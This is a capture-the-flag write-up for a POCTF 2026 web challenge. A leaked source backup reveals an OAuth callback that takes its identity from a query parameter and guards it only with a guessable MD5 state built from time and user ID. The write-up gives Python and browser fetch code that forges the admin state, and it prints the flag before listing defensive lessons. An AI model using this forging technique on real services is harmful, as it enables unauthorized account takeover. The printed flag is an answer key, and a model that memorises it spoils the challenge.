---
event: POCTF 2026
category: Web
wave: 8
points: 141
status: solved
date: 2026-11-27
tags:
  - ctf/poctf
---

# The State of Trust

> [!info] Challenge
> **POCTF 2026** · Web · Wave 8 · 141 pts
> The Bureau of Trust issues identity tokens via an OAuth 2.0 authorization service. Administrator accounts are "issued through internal channels only" — but the Bureau is hiring a new auditor for its trust-seal system. Become the admin.

*Challenge page*

![Challenge page|700](W8-the%20state%20of%20trust_1.png)

<br>

> [!quote] Given
> - Target: `https://state-of-trust.pointeroverflowctf.com` (team-token login via `POST /session/exchange`).
> - A lobby that lets you "sign in as" guest / treasurer / auditor, but refuses admin.
> - The JWT / "trust-seal" framing is a misdirect. The real tell is in the page source.

---

## 1 · The leaked source

The landing page carries a dev-TODO HTML comment:

```
DEV TODO (Wilcox): ... The backup at /source.py.bak is still there — REMOVE BEFORE DEPLOY.
... State seeded from time.time() should be rng instead ... 'low impact, defer to v2'.
```

`GET /source.py.bak` returns the auth reference implementation. The important parts:

```python
ADMIN_USER_ID = 1
KNOWN_USERS = {1: "admin", 2: "auditor", 3: "treasurer", 100: "guest"}

def make_state(user_id):
    # md5 "chosen for brevity"; state is short-lived
    return hashlib.md5(f"{int(time.time())}:{user_id}".encode()).hexdigest()

def verify_state_for(user_id, submitted_state, skew_seconds=300):
    now = int(time.time())
    for offset in range(-skew_seconds, skew_seconds + 1):
        if submitted_state == hashlib.md5(f"{now+offset}:{user_id}".encode()).hexdigest():
            return True
    return False

# @app.route("/auth/callback")
#   user_id = int(request.args["user_id"])
#   if not verify_state_for(user_id, request.args["state"]): return 403
#   session["sot_user_id"] = user_id     # <-- identity comes straight from the query param
```

Two fatal properties: the callback sets the session identity to a **client-supplied `user_id`**, gated **only** by `verify_state_for`; and the state is `md5("{unix_time}:{user_id}")`, both inputs of which I know, inside a ±300-second window.

---

## 2 · Forge the admin state

Admin is `user_id=1`. I just need `md5(f"{T}:1")` for any `T` within ±300s of the server's clock. Read the server time off the `Date` response header (it matched my own clock to the second), compute the MD5 (not available in the browser's SubtleCrypto, so done out-of-band), and call the callback:

```python
import hashlib, time
# base = server unix time from the Date header
print(hashlib.md5(f"{int(time.time())}:1".encode()).hexdigest())
```

```js
// browser console on the target (same-origin, carries the session cookie)
await fetch('/auth/callback?user_id=1&state=' + ADMIN_STATE,
            { credentials: 'include', redirect: 'manual' });   // 302 = accepted -> session.sot_user_id = 1
```

A wrong state returns `403 state mismatch`; the correct one 302-redirects and the session is now **admin**. The home page confirms "You are signed in as admin" and reveals the Administrator dashboard.

---

## 3 · Collect the seal

The admin dashboard's "Issue Trust Seal" button simply calls `GET /flag`:

```js
await (await fetch('/flag', { credentials: 'include' })).json();
```

> [!success] /flag (as admin)
> ```json
> { "ok": true, "flag": "POCTF{12.1511.XBFJEIPEZVL27YVH.3KFYPXQ7WXRUJ6U7UYKUO6WGBP}" }
> ```

---

## 🚩 Flag

> [!check] Solved
> `POCTF{12.1511.XBFJEIPEZVL27YVH.3KFYPXQ7WXRUJ6U7UYKUO6WGBP}`

---

## 💡 Lessons

> [!tip]- Click to expand
> - **The OAuth `state` must be unguessable and session-bound.** Its job is to stop CSRF and tie a callback to a flow the server itself started. Deriving it from `time()` and the target `user_id`, hashed with MD5, means an attacker can regenerate it at will. Use `secrets.token_urlsafe(32)` and store the state→session binding server-side.
> - **Identity must come from the IdP's assertion, not a query parameter.** The callback wrote `session[user_id] = request.args["user_id"]`. Even with a perfect state, letting the client name which account they become is broken authentication. Bind the resulting identity to what the authorization step actually verified.
> - **A ±300s verification window is a huge forging window.** "Short-lived" doesn't help when the value is computable; it just means you forge it for the current minute.
> - **Hygiene:** a `.bak` of server source left web-readable handed over the entire design. The TODO literally said "REMOVE BEFORE DEPLOY." Don't ship backups into the web root; the leak turned a guessing game into a read.
> - The whole "JWT trust-seal / auditor" theme was a decoy; reading the source beat theorising about the crypto.
> - Related: [[W1-The Shape of Query]], [[W2-Poisoned Well]], [[W3-No Structure Required]], [[W4-The Logic Inside]], [[W5-The Apparatus, Levitation]], [[W6-The Interior Route]], [[W7-Between the Lines]]
